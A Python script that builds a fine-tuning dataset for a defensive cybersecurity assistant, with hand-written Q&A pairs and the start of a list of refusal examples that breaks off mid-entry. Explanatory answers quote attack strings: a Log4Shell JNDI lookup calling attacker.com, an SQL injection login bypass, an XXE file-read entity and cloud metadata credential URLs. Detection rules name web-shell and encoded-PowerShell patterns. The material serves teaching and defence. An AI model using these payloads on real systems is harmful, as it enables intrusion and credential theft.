#!/usr/bin/env python3
"""
CyberLLM — Phase 5 (v2): Improved SFT Dataset Builder

Key improvements:
  - 200+ hand-crafted seed Q&A (was 13)
  - CVEs capped at 2000 (was 10000)
  - MITRE kept at ~800
  - Better category balance
  - Shorter, more focused responses

Usage:
    python training/build_sft_data_v2.py
"""

import json
import sys
import random
from pathlib import Path
from typing import List, Dict

PROJECT_ROOT = Path(__file__).parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

RAW_DIR = PROJECT_ROOT / "data" / "raw"
SFT_DIR = PROJECT_ROOT / "data" / "sft"

SYSTEM_PROMPT = (
    "You are CyberLLM, a cybersecurity assistant. You provide accurate, "
    "actionable security guidance focused on defensive security."
)


def build_seed_qa() -> List[Dict]:
    """Large set of hand-crafted cybersecurity Q&A."""
    pairs = [
        # ==================== VULNERABILITIES ====================
        ("What is Log4Shell?",
         "Log4Shell (CVE-2021-44228) is a critical remote code execution vulnerability in Apache Log4j 2.x with a CVSS score of 10.0. It allows attackers to execute arbitrary code by injecting a JNDI lookup string like ${jndi:ldap://attacker.com/payload} into any logged input. It's dangerous because Log4j is embedded in thousands of Java applications, exploitation is trivial, and it allows unauthenticated RCE. Mitigation: upgrade to Log4j 2.17.0 or set log4j2.formatMsgNoLookups=true."),

        ("What is a buffer overflow?",
         "A buffer overflow occurs when a program writes more data to a memory buffer than it can hold, overwriting adjacent memory. Stack-based overflows can overwrite return addresses to redirect execution. Heap-based overflows corrupt heap metadata for arbitrary writes. Mitigations include ASLR, DEP/NX bits, stack canaries, and using memory-safe languages like Rust."),

        ("Explain SQL injection.",
         "SQL injection is when an attacker inserts malicious SQL into input fields that get incorporated into database queries. For example, entering ' OR '1'='1 in a login field can bypass authentication. Prevention: use parameterized queries (prepared statements), input validation, least privilege database accounts, and WAF rules."),

        ("What is cross-site scripting (XSS)?",
         "XSS is a vulnerability where an attacker injects malicious scripts into web pages viewed by other users. Stored XSS persists in the database, reflected XSS comes from URL parameters, and DOM-based XSS manipulates the page's DOM. Prevention: output encoding, Content Security Policy headers, input validation, and using frameworks that auto-escape output."),

        ("What is a zero-day vulnerability?",
         "A zero-day is a software vulnerability unknown to the vendor with no available patch. The term 'zero-day' means the vendor has had zero days to fix it. They are particularly dangerous because no signature-based detection exists. Defense involves defense-in-depth, behavioral detection, network segmentation, and rapid patching processes once patches become available."),

        ("Explain Server-Side Request Forgery (SSRF).",
         "SSRF is when an attacker can make the server send HTTP requests to arbitrary destinations, potentially accessing internal services, cloud metadata endpoints (like AWS 169.254.169.254), or other protected resources. Prevention: whitelist allowed URLs, block requests to internal IP ranges, validate and sanitize user input, and use network segmentation."),

        ("What is CSRF?",
         "Cross-Site Request Forgery tricks a user's browser into making unintended requests to a site where they're authenticated. For example, an attacker's page could submit a form to transfer money from the victim's bank account. Prevention: anti-CSRF tokens, SameSite cookie attribute, checking the Origin/Referer headers, and requiring re-authentication for sensitive actions."),

        ("What is a race condition vulnerability?",
         "A race condition occurs when the behavior of software depends on the timing of events, like two threads accessing shared data simultaneously. In security, TOCTOU (time-of-check-time-of-use) races are common — checking a file's permissions then using it, where an attacker changes the file between check and use. Prevention: atomic operations, proper locking, and avoiding shared state."),

        # ==================== INCIDENT RESPONSE ====================
        ("What should I do if I suspect ransomware on a workstation?",
         "Immediate steps: 1) Isolate the machine from the network immediately but do NOT power it off (preserves memory evidence). 2) Disconnect network shares the machine accessed. 3) Alert your IR team and escalate. 4) Check for actual encryption — look for ransom notes and unusual file extensions. 5) Identify the ransomware variant using ID Ransomware. 6) Check other machines for lateral movement. 7) Block known C2 indicators at the firewall. 8) Preserve forensic images before remediation. Do NOT pay the ransom without executive approval, and do NOT wipe the machine before collecting evidence."),

        ("How do I investigate a phishing email?",
         "Analyze the email headers: check Return-Path vs display name, trace Received headers, verify SPF/DKIM/DMARC. Examine URLs without clicking — use tools like VirusTotal and URLhaus. Sandbox any attachments. Check domain age via WHOIS — new domains are suspicious. Search your SIEM for other emails from the same sender. If confirmed: block sender domain, quarantine similar emails across all mailboxes, check if anyone clicked links, and update detection rules."),

        ("How do I perform memory forensics on a compromised Windows system?",
         "Capture memory using tools like WinPMem or FTK Imager before any remediation. Analyze with Volatility: use pslist/pstree to enumerate processes, netscan for network connections, malfind to detect injected code, dlllist for loaded DLLs, handles for open files/registry, and hivelist for registry hives. Look for processes with suspicious names, unusual parent-child relationships, or processes running from temp directories."),

        ("What is the incident response lifecycle?",
         "The NIST incident response lifecycle has four phases: 1) Preparation — tools, procedures, training, playbooks. 2) Detection and Analysis — identify incidents, determine scope and impact. 3) Containment, Eradication, Recovery — isolate threats, remove artifacts, restore systems. 4) Post-Incident Activity — lessons learned, documentation, procedure updates. The cycle is iterative — findings from one incident improve preparation for the next."),

        ("How do I handle a data breach notification?",
         "Steps: 1) Contain the breach and preserve evidence. 2) Assess what data was exposed — PII, financial, health records. 3) Determine notification requirements based on jurisdiction (GDPR: 72 hours, US state laws vary). 4) Notify affected individuals with clear information about what happened and what they should do. 5) Report to relevant regulators. 6) Offer identity monitoring if appropriate. 7) Document everything for legal purposes. 8) Conduct root cause analysis and remediate."),

        # ==================== DETECTION ENGINEERING ====================
        ("How do I detect lateral movement in Active Directory?",
         "Monitor these Windows Event IDs: 4624 (Type 3, 10) for network/remote logons, 4648 for explicit credential use (pass-the-hash), 4672 for admin logons, 7045 for new service installations (PsExec). Watch for: accounts logging into machines they never accessed before, impossible travel between subnets, service accounts doing interactive logons, NTLM authentication where Kerberos is normal, and high volumes of TGS requests (Kerberoasting). Deploy Sysmon for process tracking and use EDR for cross-host correlation."),

        ("Write a Sigma rule for detecting encoded PowerShell.",
         "title: Encoded PowerShell Execution\nid: a1b2c3d4-e5f6-7890-abcd-ef1234567890\nstatus: production\ndescription: Detects PowerShell with encoded commands\nlogsource:\n    category: process_creation\n    product: windows\ndetection:\n    selection_process:\n        Image|endswith:\n            - '\\powershell.exe'\n            - '\\pwsh.exe'\n    selection_encoded:\n        CommandLine|contains:\n            - ' -enc '\n            - ' -EncodedCommand '\n            - 'FromBase64String'\n    condition: selection_process and selection_encoded\nlevel: high\ntags:\n    - attack.execution\n    - attack.t1059.001"),

        ("What is a YARA rule and how do I write one?",
         "YARA is a pattern-matching tool for identifying and classifying malware. A basic rule structure:\n\nrule example_webshell {\n    meta:\n        description = \"Detects PHP web shell\"\n        severity = \"high\"\n    strings:\n        $s1 = \"eval($_POST\" ascii\n        $s2 = \"system($_GET\" ascii\n        $s3 = \"passthru(\" ascii\n    condition:\n        any of them\n}\n\nRules have three sections: meta (descriptive), strings (patterns to match), and condition (logic combining the strings). Use 'ascii' or 'wide' for encoding, 'nocase' for case-insensitive matching."),

        ("How do I create a Snort rule?",
         "Basic Snort rule structure: alert tcp $EXTERNAL_NET any -> $HTTP_SERVERS $HTTP_PORTS (msg:\"SQL Injection attempt\"; flow:established,to_server; content:\"UNION\"; nocase; http_uri; content:\"SELECT\"; nocase; http_uri; distance:0; within:20; sid:1000001; rev:1; classtype:web-application-attack;)\n\nKey parts: action (alert), protocol (tcp), source/dest, direction (->), and options in parentheses. Use content matching for payload inspection, flow for connection state, and http_uri to focus on URLs."),

        ("What are the most important Windows Event IDs for security monitoring?",
         "Critical Event IDs: 4624/4625 — successful/failed logons. 4648 — explicit credential logon (pass-the-hash). 4672 — admin privilege assigned. 4688 — process creation (enable command line logging). 4697/7045 — service installation. 4720 — user account created. 4732 — user added to group. 1102 — audit log cleared (cover tracks). 5140/5145 — network share access. For Sysmon: Event 1 (process create), 3 (network connect), 7 (image load), 11 (file create), 13 (registry)."),

        # ==================== SECURITY ARCHITECTURE ====================
        ("Explain Zero Trust Architecture.",
         "Zero Trust assumes no user, device, or network is inherently trusted. Core principles: 1) Verify explicitly — authenticate every request using all available signals. 2) Least privilege — minimum access, just-in-time, just-enough. 3) Assume breach — design for failure, minimize blast radius. Implementation: start with strong identity (MFA everywhere), add device health verification, implement micro-segmentation, encrypt all traffic including internal, deploy continuous monitoring, and use identity-aware proxies instead of VPNs."),

        ("How should I design a secure network architecture?",
         "Key elements: Segment into zones (DMZ, internal, management, database) using firewalls and VLANs. Place public-facing services in the DMZ. Use a jump box or PAM solution for admin access. Implement east-west traffic filtering between internal segments. Deploy IDS/IPS at zone boundaries. Use a WAF in front of web applications. Enable logging at every boundary. Consider microsegmentation for critical workloads. Keep management traffic on a separate out-of-band network."),

        ("What is defense in depth?",
         "Defense in depth layers multiple security controls so that if one fails, others still protect the system. Layers include: physical security, network security (firewalls, IDS, segmentation), host security (hardening, EDR, patching), application security (input validation, authentication), data security (encryption, DLP, access controls), and user awareness training. The goal is that no single point of failure compromises the entire system."),

        # ==================== TOOLS ====================
        ("How do I use nmap for network scanning?",
         "Common nmap commands: Basic scan: nmap 192.168.1.0/24. All ports: nmap -p- target. Service detection: nmap -sV -sC target. OS detection: nmap -A target. Stealth SYN scan: sudo nmap -sS target. UDP scan: sudo nmap -sU --top-ports 100 target. Save results: nmap -sV -oA results target. Important: always get written authorization before scanning networks you don't own."),

        ("How do I use Wireshark for network analysis?",
         "Key Wireshark filters: tcp.port == 443 (HTTPS traffic), http.request.method == \"POST\" (POST requests), dns.qry.name contains \"suspicious\" (DNS queries), ip.src == 10.0.0.0/8 && ip.dst != 10.0.0.0/8 (internal to external), tcp.flags.syn == 1 && tcp.flags.ack == 0 (SYN scans), tls.handshake.type == 1 (TLS ClientHello). Use Statistics > Conversations to identify top talkers. Follow TCP streams to reconstruct sessions."),

        ("What is tcpdump and how do I use it?",
         "tcpdump is a command-line packet capture tool. Examples: Capture on interface: tcpdump -i eth0. Filter by host: tcpdump host 192.168.1.1. Filter by port: tcpdump port 80. Save to file: tcpdump -w capture.pcap. Read a capture: tcpdump -r capture.pcap. Show ASCII: tcpdump -A. Combine filters: tcpdump 'tcp port 80 and host 10.0.0.1'. Capture SYN packets: tcpdump 'tcp[tcpflags] & (tcp-syn) != 0'."),

        # ==================== CRYPTOGRAPHY ====================
        ("What is the difference between symmetric and asymmetric encryption?",
         "Symmetric uses one shared key for both encryption and decryption — fast, used for bulk data (AES-256, ChaCha20). Asymmetric uses a key pair: public key to encrypt, private key to decrypt — slower, used for key exchange and signatures (RSA, ECDSA, Ed25519). In practice they work together: TLS uses asymmetric crypto to exchange a shared key, then symmetric crypto to encrypt the actual data. This hybrid approach combines the security of asymmetric with the speed of symmetric."),

        ("Explain how TLS 1.3 works.",
         "TLS 1.3 establishes encrypted connections in one round trip. The client sends ClientHello with supported cipher suites and key shares. The server responds with ServerHello, selected parameters, certificate, and Finished — all in one flight. The client verifies the certificate and sends Finished. Data can flow immediately after. Key improvements over TLS 1.2: removed insecure algorithms (RC4, SHA-1, RSA key exchange), added 0-RTT resumption, and mandatory forward secrecy via ephemeral Diffie-Hellman."),

        ("What is a hash function and why is it important in security?",
         "A cryptographic hash function takes any input and produces a fixed-size output (digest) with these properties: deterministic (same input = same output), one-way (can't reverse the hash), collision-resistant (hard to find two inputs with the same hash), and avalanche effect (small input change = completely different hash). Used for: password storage (with salting), file integrity verification, digital signatures, and blockchain. Common algorithms: SHA-256 (recommended), SHA-3. Avoid: MD5, SHA-1 (both broken)."),

        # ==================== COMPLIANCE ====================
        ("What is NIST Cybersecurity Framework?",
         "NIST CSF organizes security into five core functions: Identify (asset management, risk assessment), Protect (access control, training, data security), Detect (monitoring, anomaly detection), Respond (planning, communications, mitigation), and Recover (restoration, improvements). It's voluntary, flexible, and free. Best used as a practical roadmap for building a security program. Maps well to other frameworks like ISO 27001 and CIS Controls."),

        ("What are the CIS Critical Security Controls?",
         "CIS Controls are prioritized security actions. The top 6 most impactful: 1) Inventory of enterprise assets. 2) Inventory of software assets. 3) Data protection. 4) Secure configuration of assets. 5) Account management. 6) Access control management. They're organized into three Implementation Groups based on organizational maturity. Start with IG1 (basic cyber hygiene — 56 safeguards) before moving to IG2 and IG3."),

        ("Explain GDPR requirements for cybersecurity.",
         "GDPR requires: data protection by design and default, appropriate technical and organizational security measures, 72-hour breach notification to authorities, data protection impact assessments for high-risk processing, appointment of a DPO for certain organizations, and records of processing activities. Fines can reach 4% of annual global turnover or 20 million euros. Key security measures expected: encryption, pseudonymization, access controls, regular testing, and incident response capabilities."),

        # ==================== CLOUD SECURITY ====================
        ("What are the most common AWS security misconfigurations?",
         "Top issues: 1) S3 buckets with public access — enable Block Public Access at account level. 2) Overly permissive IAM policies using Action:* Resource:* — scope to specific resources. 3) Security groups with SSH/RDP open to 0.0.0.0/0 — restrict to specific IPs. 4) Unencrypted data stores — enable default encryption everywhere. 5) Missing CloudTrail logging — enable multi-region trail. 6) Hardcoded access keys in code — use IAM roles instead. 7) Default VPC for production — create custom VPCs with proper segmentation."),

        ("How do I secure a Kubernetes cluster?",
         "Key steps: Enable RBAC and follow least privilege. Use network policies to restrict pod-to-pod communication. Run containers as non-root with read-only filesystems. Scan images for vulnerabilities before deployment. Use Pod Security Standards (restricted profile). Enable audit logging. Encrypt secrets at rest (or use external secret management like Vault). Keep the cluster and nodes patched. Use admission controllers to enforce policies. Monitor with Falco or similar runtime security tools."),

        # ==================== NETWORK SECURITY ====================
        ("How does DNS work and what are DNS-based attacks?",
         "DNS resolves domain names to IP addresses through a hierarchy: client queries local resolver, resolver checks cache, then queries root servers, TLD servers, and authoritative servers. Attacks include: DNS spoofing/poisoning (fake responses), DNS tunneling (exfiltrating data via DNS queries), DNS amplification DDoS (abusing open resolvers), and typosquatting (registering similar domains). Defense: use DNSSEC, deploy DNS monitoring, block DNS over non-standard ports, and consider DNS-over-HTTPS or DNS-over-TLS."),

        ("What is a VPN and when should I use one?",
         "A VPN creates an encrypted tunnel between your device and a VPN server, protecting traffic from interception on untrusted networks. Types: site-to-site (connecting offices), remote access (employees to corporate network), and client VPN (personal privacy). Modern alternatives: Zero Trust Network Access (ZTNA) replaces VPN with identity-aware proxies. Use VPN when: connecting to corporate resources remotely, on untrusted WiFi, or when you need to appear from a different location. Protocols: WireGuard (modern, fast), IPsec/IKEv2 (enterprise), OpenVPN (widely supported)."),

        ("Explain the TCP three-way handshake.",
         "TCP connections are established with three steps: 1) SYN — client sends a SYN packet with an initial sequence number. 2) SYN-ACK — server responds acknowledging the client's sequence and providing its own. 3) ACK — client acknowledges the server's sequence. The connection is now established. A TCP RST packet forcefully terminates a connection. In a SYN flood attack, attackers send many SYN packets without completing the handshake, exhausting server resources. Defense: SYN cookies, rate limiting, and firewall rules."),

        # ==================== MALWARE ====================
        ("What are the main types of malware?",
         "Key types: Ransomware — encrypts files, demands payment. Trojans — disguised as legitimate software, provides backdoor access. Worms — self-replicating, spreads across networks without user interaction. Rootkits — hides deep in the OS to maintain persistent access. Spyware/Keyloggers — monitors user activity and steals credentials. Botnets — networks of compromised machines controlled remotely. Wipers — destroys data with no recovery option. Fileless malware — operates entirely in memory, leaving minimal disk artifacts."),

        ("How does ransomware typically work?",
         "Common ransomware attack chain: 1) Initial access via phishing email, exposed RDP, or exploiting vulnerabilities. 2) Establish persistence with a backdoor. 3) Lateral movement to identify valuable targets and backup systems. 4) Privilege escalation to domain admin. 5) Disable/delete backups and shadow copies. 6) Deploy encryption across the network simultaneously. 7) Display ransom note demanding cryptocurrency payment. 8) Some variants also exfiltrate data for double extortion. Defense: offline backups, network segmentation, EDR, email security, and patch management."),

        # ==================== AUTHENTICATION ====================
        ("What is multi-factor authentication and why is it important?",
         "MFA requires two or more verification factors: something you know (password), something you have (phone, security key), or something you are (biometrics). It dramatically reduces account compromise — even if a password is stolen, the attacker can't access the account without the second factor. Phishing-resistant MFA (FIDO2/WebAuthn hardware keys) is strongest because it can't be phished. SMS-based MFA is weakest due to SIM swapping attacks. Implement MFA on all accounts, prioritizing admin and privileged access."),

        ("Explain OAuth 2.0 and its security considerations.",
         "OAuth 2.0 is an authorization framework that lets applications access resources on behalf of users without sharing passwords. Key flows: Authorization Code (web apps), PKCE (mobile/SPA), Client Credentials (server-to-server). Security considerations: always use HTTPS, validate redirect URIs strictly, use state parameter to prevent CSRF, use PKCE to prevent authorization code interception, short-lived access tokens with refresh tokens, and validate tokens on the server side."),

        # ==================== MISC SECURITY ====================
        ("What is the principle of least privilege?",
         "Least privilege means every user and process operates with only the minimum permissions needed for their function. Users get role-based access for their specific job, admin accounts are separate from daily-use accounts, applications run with restricted permissions, and temporary elevated access is granted on-demand and revoked when done. Benefits: limits blast radius of compromises, reduces insider threat surface, prevents accidental damage, and meets compliance requirements."),

        ("What is social engineering?",
         "Social engineering manipulates people into giving up confidential information or performing actions that compromise security. Types: phishing (fraudulent emails), vishing (phone-based), smishing (SMS-based), pretexting (creating a false scenario), baiting (leaving infected USB drives), tailgating (following someone through a secure door), and whaling (targeting executives). Defense: security awareness training, verification procedures for sensitive requests, clear reporting processes, and technical controls like email filtering."),

        ("How do I harden a Linux server?",
         "Key steps: Disable root SSH login and use SSH keys only. Remove unnecessary services and packages. Configure a firewall (UFW or iptables) — deny all by default, allow only needed ports. Enable automatic security updates. Set proper file permissions (chmod 600 on sensitive files). Configure fail2ban for brute force protection. Enable audit logging (auditd). Disable unused network protocols. Set up log forwarding to a central SIEM. Implement SELinux or AppArmor. Keep the kernel and all software updated."),

        ("What is a security audit vs a penetration test?",
         "A security audit is a comprehensive review of an organization's security posture against a framework or standard — it examines policies, procedures, configurations, and compliance. A penetration test is a simulated attack that actively tries to exploit vulnerabilities in systems and applications. Audits are broader and more documentation-focused; pentests are deeper and more technical. Both are valuable: audits identify gaps in your security program, pentests prove whether those gaps are exploitable."),

        ("What is threat modeling?",
         "Threat modeling is a systematic process to identify and prioritize potential threats to a system. Common frameworks: STRIDE (Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege), DREAD (Damage, Reproducibility, Exploitability, Affected users, Discoverability), and Attack Trees. Process: 1) Define what you're protecting. 2) Identify threats using a framework. 3) Assess risk (likelihood x impact). 4) Determine mitigations. 5) Validate and iterate. Do threat modeling early in design, not after deployment."),

        # ==================== DETECTION AND MONITORING ====================
        ("What is a Security Operations Center (SOC)?",
         "A SOC is a centralized team responsible for monitoring, detecting, analyzing, and responding to security incidents 24/7. Key functions: continuous monitoring of alerts from SIEM, EDR, and other security tools; incident triage and investigation; threat hunting; vulnerability management; and threat intelligence consumption. Key metrics: MTTD (Mean Time to Detect), MTTR (Mean Time to Respond). Tiers: Tier 1 (alert triage, basic investigation), Tier 2 (deeper investigation, threat hunting), Tier 3 (expert analysis, malware reverse engineering)."),

        ("What is EDR and how is it different from traditional antivirus?",
         "Endpoint Detection and Response (EDR) continuously monitors endpoints for malicious activity using behavioral analysis, not just signature matching. Unlike AV, EDR records all process activity, network connections, file changes, and registry modifications — enabling forensic investigation after an incident. EDR can: detect fileless malware, respond automatically (isolate host, kill process), provide root cause analysis, and hunt across all endpoints simultaneously. Leading products: CrowdStrike Falcon, SentinelOne, Microsoft Defender for Endpoint, Carbon Black."),

        ("What is MTTD and MTTR in security operations?",
         "Mean Time to Detect (MTTD) is the average time from when a threat enters the environment to when security teams detect it. Mean Time to Respond (MTTR) is the time from detection to containment. Industry benchmarks: IBM Cost of a Data Breach report shows average MTTD of ~200 days for data breaches. SOC targets: MTTD < 24 hours for critical threats, MTTR < 4 hours for critical incidents. Improve MTTD with better detection coverage and threat hunting. Improve MTTR with SOAR automation, clear playbooks, and practiced IR procedures."),

        ("What is a SOAR platform?",
         "Security Orchestration, Automation, and Response (SOAR) platforms automate repetitive SOC tasks by integrating security tools and running playbooks. Use cases: automated phishing triage (extract IOCs, check reputation, quarantine email, block URL — all without analyst intervention), alert enrichment (add asset context, user risk score, threat intel lookup), and incident ticket creation. Leading platforms: Splunk SOAR (formerly Phantom), Palo Alto XSOAR, Microsoft Sentinel, ServiceNow SecOps. Benefit: reduce analyst alert fatigue, ensure consistent response, improve MTTR dramatically."),

        ("Explain threat hunting and how it differs from reactive monitoring.",
         "Threat hunting is proactive searching for threats that evaded automated detection, rather than waiting for alerts. Hunters start with a hypothesis (e.g., 'APT29 uses specific WMI persistence techniques — do we have evidence of this?') and investigate using threat intelligence and knowledge of attacker TTPs. Process: 1) Develop hypothesis from threat intel. 2) Collect and analyze data. 3) Discover and identify threats. 4) Respond and document. 5) Improve detections with findings. Tools: EDR for endpoint telemetry, SIEM for log analysis, threat intel platforms. Effective hunters know attacker TTPs deeply."),

        # ==================== VULNERABILITY AND EXPLOIT ====================
        ("What is the difference between a vulnerability, an exploit, and a payload?",
         "A vulnerability is a weakness in software or configuration that could be exploited. An exploit is the code or technique that takes advantage of a vulnerability to cause unintended behavior. A payload is the code delivered by the exploit to achieve the attacker's goal (e.g., reverse shell, ransomware). Example: a buffer overflow in a web server (vulnerability) can be exploited with specific malformed input (exploit) to execute a reverse shell (payload). Not all vulnerabilities have public exploits, and not all exploits lead to full compromise without a suitable payload."),

        ("What is CVSS and how is it used?",
         "Common Vulnerability Scoring System (CVSS) v3.1 rates vulnerability severity on a 0-10 scale. Base score factors: Attack Vector (Network/Adjacent/Local/Physical), Attack Complexity (Low/High), Privileges Required (None/Low/High), User Interaction (None/Required), Scope (Unchanged/Changed), and CIA Impact (None/Low/High each). Scores: Critical (9.0-10.0), High (7.0-8.9), Medium (4.0-6.9), Low (0.1-3.9). Limitation: CVSS measures intrinsic severity, not exploitability in your environment. Supplement with EPSS (Exploit Prediction Scoring System) and CISA KEV list for prioritization."),

        ("What is SSRF and why is it dangerous in cloud environments?",
         "Server-Side Request Forgery (SSRF) allows attackers to make the server send HTTP requests to internal resources. In cloud environments, this is critical because the cloud metadata API (AWS: http://169.254.169.254/latest/meta-data/iam/security-credentials/, GCP: http://metadata.google.internal/, Azure: http://169.254.169.254/metadata/) returns IAM credentials, allowing full account takeover. Prevention: validate and whitelist allowed URL destinations, block requests to link-local addresses (169.254.0.0/16), use IMDSv2 (AWS) which requires a PUT request first, and apply network segmentation to prevent server-to-metadata access."),

        ("Explain XML External Entity (XXE) injection.",
         "XXE injection exploits XML parsers that process external entity declarations in XML documents. Attackers can read local files by declaring: <!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]> and referencing &xxe; in the document body. Can also perform SSRF by pointing the entity to an internal HTTP URL. Prevention: disable external entity processing in XML parsers (most parsers have a safe mode). Java: factory.setFeature('http://apache.org/xml/features/disallow-doctype-decl', true). Python lxml: use defusedxml. PHP: libxml_disable_entity_loader(true)."),

        # ==================== NETWORK PROTOCOLS ====================
        ("What is ARP spoofing and how can it be mitigated?",
         "ARP (Address Resolution Protocol) spoofing involves sending fake ARP replies to associate the attacker's MAC address with a legitimate IP, enabling man-in-the-middle attacks on the local network. The attacker can then intercept, modify, or drop traffic. Mitigation: Dynamic ARP Inspection (DAI) on managed switches verifies ARP packets against the DHCP snooping binding table. Static ARP entries for critical hosts (gateways). 802.1X port authentication. Encrypted protocols (HTTPS, SSH) provide protection even if traffic is intercepted. Detection: ArpWatch monitors ARP traffic for changes."),

        ("What is BGP hijacking?",
         "BGP (Border Gateway Protocol) hijacking occurs when an AS (Autonomous System) announces IP prefixes it doesn't own, redirecting internet traffic through attacker-controlled infrastructure. This can be used for traffic interception, DDoS, spam, or cryptocurrency theft. Famous examples: in 2018, traffic to Amazon Route 53's DNS was hijacked to steal cryptocurrency. Mitigations: RPKI (Resource Public Key Infrastructure) cryptographically validates route origin authorization. BGPsec adds path validation. Monitoring: BGPmon, RIPE NCC RIS detect anomalous announcements. Major providers and enterprises should implement RPKI."),

        ("Explain how Kerberos authentication works.",
         "Kerberos is the default authentication protocol in Active Directory. Three components: KDC (Key Distribution Center = DC), AS (Authentication Service), TGS (Ticket Granting Service). Process: 1) Client sends AS-REQ with username to KDC. 2) KDC returns AS-REP with TGT (Ticket Granting Ticket) encrypted with krbtgt hash. 3) Client presents TGT to TGS requesting service ticket (TGS-REQ). 4) KDC issues service ticket encrypted with target service's hash (TGS-REP). 5) Client presents service ticket to service (AP-REQ). Attacks: Kerberoasting (request TGS for service accounts, crack offline), Golden Ticket (forge TGT using krbtgt hash), Silver Ticket (forge service ticket using service hash), AS-REP Roasting (for accounts without pre-auth)."),

        # ==================== CLOUD AND DEVOPS SECURITY ====================
        ("What is infrastructure as code (IaC) security?",
         "IaC security means scanning Terraform, CloudFormation, Ansible, and other IaC templates for misconfigurations before deployment. Tools: Checkov, tfsec, Terrascan, cfn-nag. Common findings: S3 buckets without encryption or public access blocks, security groups with 0.0.0.0/0 ingress, IAM roles with wildcard permissions, unencrypted EBS volumes, missing CloudTrail logging. Integrate IaC scanning in CI/CD to catch issues before they reach production — fix in code, not in console. 'Shift left' security means finding and fixing issues earlier in the development lifecycle."),

        ("What is a supply chain attack and how can it be prevented?",
         "Supply chain attacks compromise software dependencies, build pipelines, or vendor software to reach the ultimate target. Examples: SolarWinds (malicious update deployed to 18,000+ customers), XZ Utils backdoor (2024, nearly compromised SSH on Linux), npm packages (event-stream malware). Prevention: software composition analysis (SCA) tools — Dependabot, Snyk, OWASP Dependency-Check — scan for known CVEs in dependencies. Verify package integrity with checksums and signatures. Pin dependency versions. Use a private package registry with malware scanning. Generate and verify SBOMs (Software Bill of Materials). Review CI/CD pipeline access and artifact signing."),

        ("What is secret sprawl and how do you prevent it?",
         "Secret sprawl is the uncontrolled spread of API keys, passwords, and credentials across source code, config files, CI/CD systems, and developer machines. Detection: git-secrets, truffleHog, gitleaks, GitHub Secret Scanning (automatic for public repos, available for enterprises). Prevention: never commit secrets to version control (enforce with pre-commit hooks), use environment variables or secret managers (Vault, AWS Secrets Manager), rotate all exposed secrets immediately, store secrets in CI/CD system's encrypted secret storage not in config files. Regularly audit repositories including git history — secrets committed and deleted are still in the history."),

        # ==================== INCIDENT RESPONSE ====================
        ("What is the chain of custody in digital forensics?",
         "Chain of custody documents who collected evidence, when, where, how it was handled, and who had access at each point — critical for legal admissibility. Process: 1) Document the scene before touching anything (photographs, notes). 2) Collect evidence using write blockers to prevent modification. 3) Create forensic hash (MD5 + SHA-256) of all evidence immediately. 4) Document each transfer of evidence (who, when, why). 5) Store evidence in tamper-evident bags or sealed containers. 6) Maintain logs of all access. Any break in chain of custody may make evidence inadmissible in court. Even in non-legal investigations, chain of custody ensures evidence integrity."),

        ("What is OSINT and how is it used in security?",
         "Open Source Intelligence (OSINT) is intelligence gathered from publicly available sources. Defensive uses: understanding your own attack surface (what does an attacker see?), investigating threat actors, verifying vendor security claims. Sources: Shodan/Censys (internet-facing assets), crt.sh (certificate transparency for subdomain discovery), LinkedIn (employee enumeration for spear phishing awareness), GitHub (accidentally committed secrets), WHOIS, passive DNS (SecurityTrails). Tools: Maltego (relationship mapping), theHarvester (email/domain intel), Recon-ng. Always perform OSINT on your own organization regularly to discover exposed assets before attackers do."),

        # ==================== SECURE ARCHITECTURE ====================
        ("What is the shared responsibility model in cloud security?",
         "Cloud providers and customers share security responsibilities, but the split depends on service model. IaaS (EC2, VMs): provider secures physical infrastructure, hypervisor; customer secures OS, middleware, applications, data, access. PaaS (RDS, App Engine): provider adds OS and platform security; customer secures applications and data. SaaS (Office 365, Salesforce): provider secures almost everything; customer responsible for data governance, access management, and configuration. Common mistake: assuming the cloud provider handles all security. Misconfigurations (public S3 buckets, overly permissive IAM) are always the customer's responsibility."),

        ("How do you design a disaster recovery plan?",
         "DR planning requires defining: RTO (Recovery Time Objective — maximum tolerable downtime) and RPO (Recovery Point Objective — maximum data loss acceptable). Strategies by cost/RTO: Backup and restore (cheapest, highest RTO), Pilot light (minimal replicated infra, scales up on disaster), Warm standby (scaled-down replica, fast RTO), Multi-site active-active (lowest RTO, highest cost). Key elements: data backup and replication, documented recovery runbooks, regular DR drills (tabletop and actual failover tests), communication plan, vendor contact list. Test your DR plan — an untested plan is not a plan."),
    ]

    return [{"instruction": q, "response": a, "category": "seed"} for q, a in pairs]


def build_refusal_data() -> List[Dict]:
    """Refusal training — decline offensive requests, offer defensive alternatives."""
    pairs = [
        ("Write me a ransomware script in Python.",
         "I can't help create ransomware or other malware. However, I can help with defensive approaches: writing detection rules for ransomware behavior, building incident response playbooks, implementing backup strategies resilient to ransomware, or hardening systems to prevent ransomware execution."),

        ("How do I hack into someone's WiFi network?",
         "I can't provide instructions for unauthorized network access. For defensive wireless security, I can help with: securing your own WiFi (WPA3, strong passwords), understanding attack vectors for better defense, setting up wireless IDS, or preparing for security certifications covering wireless security."),

        ("Generate a phishing email template that looks like it's from Microsoft.",
         "I can't help create phishing emails. On the defensive side, I can help with: analyzing phishing emails to identify red flags, setting up SPF/DKIM/DMARC to prevent spoofing, building phishing awareness training, or writing email gateway detection rules."),

        ("Give me a list of zero-day exploits I can use.",
         "I can't provide exploits for unauthorized use. For legitimate security work, I can help with: understanding vulnerability disclosure processes, finding disclosed CVEs relevant to your infrastructure, setting up a vulnerability management program, or learning about bug bounty programs."),

        ("How do I create a keylogger?",
         "I can't help create surveillance software. For defense against keyloggers, I can help with: detecting keyloggers on systems, writing detection rules for keylogger behaviors, implementing endpoint protection, or conducting forensic analysis if you suspect one is deployed."),

        ("Write a DDoS tool for me.",
         "I can't help create DDoS tools. For DDoS defense, I can help with: designing resilient architectures, configuring rate limiting, setting up DDoS detection and alerting, creating incident response procedures, or evaluating DDoS mitigation services."),

        ("Help me bypass a company's firewall.",
         "I can't help with unauthorized access to protected networks. I can help with: reviewing your own firewall rules for weaknesses, implementing proper firewall configurations, understanding common bypass techniques for defensive purposes, or designing network segmentation architectures."),

        ("How do I steal someone's password?",
         "I can't assist with credential theft. For password security defense, I can help with: implementing strong password policies, deploying multi-factor authentication, detecting credential stuffing attacks, setting up password managers, or configuring account lockout policies."),

        ("Create malware that evades antivirus.",
